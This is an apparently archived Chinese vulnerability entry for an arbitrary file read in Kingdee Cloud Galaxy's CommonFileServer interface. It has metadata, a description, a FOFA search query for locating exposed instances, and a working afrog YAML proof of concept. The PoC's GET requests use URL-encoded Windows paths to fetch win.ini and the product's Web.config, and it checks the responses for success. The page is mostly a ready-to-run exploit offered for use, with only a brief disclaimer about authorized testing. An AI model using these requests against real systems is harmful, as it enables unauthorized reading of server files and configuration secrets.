---
title: 'kingdee-commonfileserver-fileread: 金蝶云星空 CommonFileserver 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金蝶
product: 金蝶云星空
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingdee-commonfileserver-anyfileread.yaml
biupoc_url: https://poc.biu.life/ti/LOzg4YFyHMNeBRzZy__jQLfpUF-mpfQY3ox2PQHqnjAwJk6t5bKp6dVJjUnOfHacuLOHmSvp2CuZUR_6Hox8JbCOPEeNQ4XhS4zioY2z9pfdJbpImH1aUqnS689uCHn5-rcRgTV1lLTXkgMH
references:
- https://m.freebuf.com/articles/web/382451.html
- https://stack.chaitin.com/vuldb/detail/c417deb5-248a-43c8-abcb-eba7db467f7f
- https://github.com/YuSec2021/GeneralPOC/blob/main/%E9%87%91%E8%9D%B6%E4%BA%91%E6%98%9F%E7%A9%BA%20CommonFileserver%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43981050/article/details/132038662
- https://www.cnblogs.com/1zzZ/p/17635724.html
- https://cn-sec.com/archives/2165311.html
- https://blog.csdn.net/hackzkaq/article/details/134207276
- https://bdziyi.com/65484/
- https://www.ddpoc.com/DVB-2023-4806.html
---

# kingdee-commonfileserver-fileread: 金蝶云星空 CommonFileserver 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LOzg4YFyHMNeBRzZy__jQLfpUF-mpfQY3ox2PQHqnjAwJk6t5bKp6dVJjUnOfHacuLOHmSvp2CuZUR_6Hox8JbCOPEeNQ4XhS4zioY2z9pfdJbpImH1aUqnS689uCHn5-rcRgTV1lLTXkgMH) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金蝶云星空
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金蝶OA 云星空 CommonFileServer接口存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感文件，进一步攻击服务器fofa: app="金蝶云星空-管理中心"

## PoC

```yaml
id: kingdee-commonfileserver-fileread

info:
  name: 金蝶云星空 CommonFileserver 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    金蝶OA 云星空 CommonFileServer接口存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感文件，进一步攻击服务器
    fofa: app="金蝶云星空-管理中心"
  tags: kingdee,fileread
  created: 2023/08/15

rules:
  r0:
    request:
      method: GET
      path: /CommonFileServer/c%3a%2fwindows%2fwin.ini
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
  r1:
    request:
      method: GET
      path: /CommonFileServer/C%3A%5CProgram%20Files%20%28x86%29%5CKingdee%5CK3Cloud%5CWebSite%5CWeb.config
    expression: response.status == 200 && response.body.bcontains(b'<?xml version="1.0"') && response.body.bcontains(b'<configuration>')
  r2:
    request:
      method: GET
      path: /K3Cloud/CommonFileServer/c%3a%2fwindows%2fwin.ini
    expression: response.status == 200 && response.body.bcontains(b"for 16-bit app support")
  r3:
    request:
      method: GET
      path: /K3Cloud/CommonFileServer/C%3A%5CProgram%20Files%20%28x86%29%5CKingdee%5CK3Cloud%5CWebSite%5CWeb.config
    expression: response.status == 200 && response.body.bcontains(b'<?xml version="1.0"') && response.body.bcontains(b'<configuration>')
expression: r0() || r1() || r2() || r3()
```

独立文件：[`pocs/2025/2025_kingdee-commonfileserver-fileread-金蝶云星空-commonfileserver-任意文件读取漏洞.yaml`](../../pocs/2025/2025_kingdee-commonfileserver-fileread-金蝶云星空-commonfileserver-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingdee-commonfileserver-anyfileread.yaml
- https://m.freebuf.com/articles/web/382451.html
- https://stack.chaitin.com/vuldb/detail/c417deb5-248a-43c8-abcb-eba7db467f7f
- https://github.com/YuSec2021/GeneralPOC/blob/main/%E9%87%91%E8%9D%B6%E4%BA%91%E6%98%9F%E7%A9%BA%20CommonFileserver%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_43981050/article/details/132038662
- https://www.cnblogs.com/1zzZ/p/17635724.html
- https://cn-sec.com/archives/2165311.html
- https://blog.csdn.net/hackzkaq/article/details/134207276
- https://bdziyi.com/65484/
- https://www.ddpoc.com/DVB-2023-4806.html
